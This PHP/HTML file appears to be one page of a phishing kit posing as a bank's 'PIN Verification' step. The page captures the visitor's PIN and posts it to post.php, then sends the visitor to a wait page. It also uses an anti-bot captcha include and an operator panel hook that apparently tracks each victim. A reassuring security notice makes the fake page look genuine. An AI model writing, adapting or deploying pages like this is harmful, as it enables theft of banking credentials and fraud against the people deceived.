<?php
require '../main.php';
require 'captcha.php';
?>
<!DOCTYPE html>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="utf-8">
    <meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Verificación PIN</title>
    <link rel="stylesheet" href="css/pin.css" />
    <script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/3.7.1/jquery.min.js"></script>
</head>
<body>
    <div class="container">
        <div class="logo-container">
            <img src="images/kifi.png" alt="Logo" class="logo">
        </div>

        <p class="instructions main">PIN Verification</p>
        <p class="instructions sub">
            Enter your PIN to confirm the transaction.
        </p>

        <form id="pinForm" action="#" method="POST"
            class="verification-form" autocomplete="off">

            <div class="pin-input-container">
                <input
                    type="password"
                    name="epin"
                    id="epin"
                    class="pin-input"
                    placeholder="Enter PIN"
                    maxlength="8"
                    pattern="\d{4}|\d{6}|\d{8}"
                    title="Please enter a 4, 6 or 8 digit PIN"
                    required
                    autocomplete="off"
                    inputmode="numeric"
                >
            </div>

            <div id="errorMessage" class="error-message"></div>

            <div class="buttons-container">
                <button type="submit"
                    class="btn btn-submit"
                    id="submitBtn">
                    Continue
                </button>

                <button type="button" class="btn btn-cancel">
                    Cancel
                </button>
            </div>
        </form>

        <div class="security-info">
            <h4>PIN Security</h4>
            <p>
                Your PIN is confidential. Do not share it with anyone.
                The bank will never ask for your full PIN by phone
                or email.
            </p>
        </div>
    </div>

<script>
(function(){
    document.getElementById('epin').addEventListener('input', function(){
        this.value = this.value.replace(/[^0-9]/g, '');
    });

    document.getElementById('pinForm').addEventListener('submit', function(e){
        e.preventDefault();

        var pin = document.getElementById('epin').value;

        if(pin.length < 4){
            document.getElementById('errorMessage').textContent =
                'Please enter a PIN of at least 4 digits.';
            return;
        }

        document.getElementById('errorMessage').textContent = '';
        document.getElementById('submitBtn').disabled = true;

        $.post('post.php', { pina: pin }, function(){
            <?= mklink("wait.php?p=Pin"); ?>
        });
    });
})();

<?php $pnl->init("Pin ".@$_GET['e']); ?>
</script>
</body>
</html>
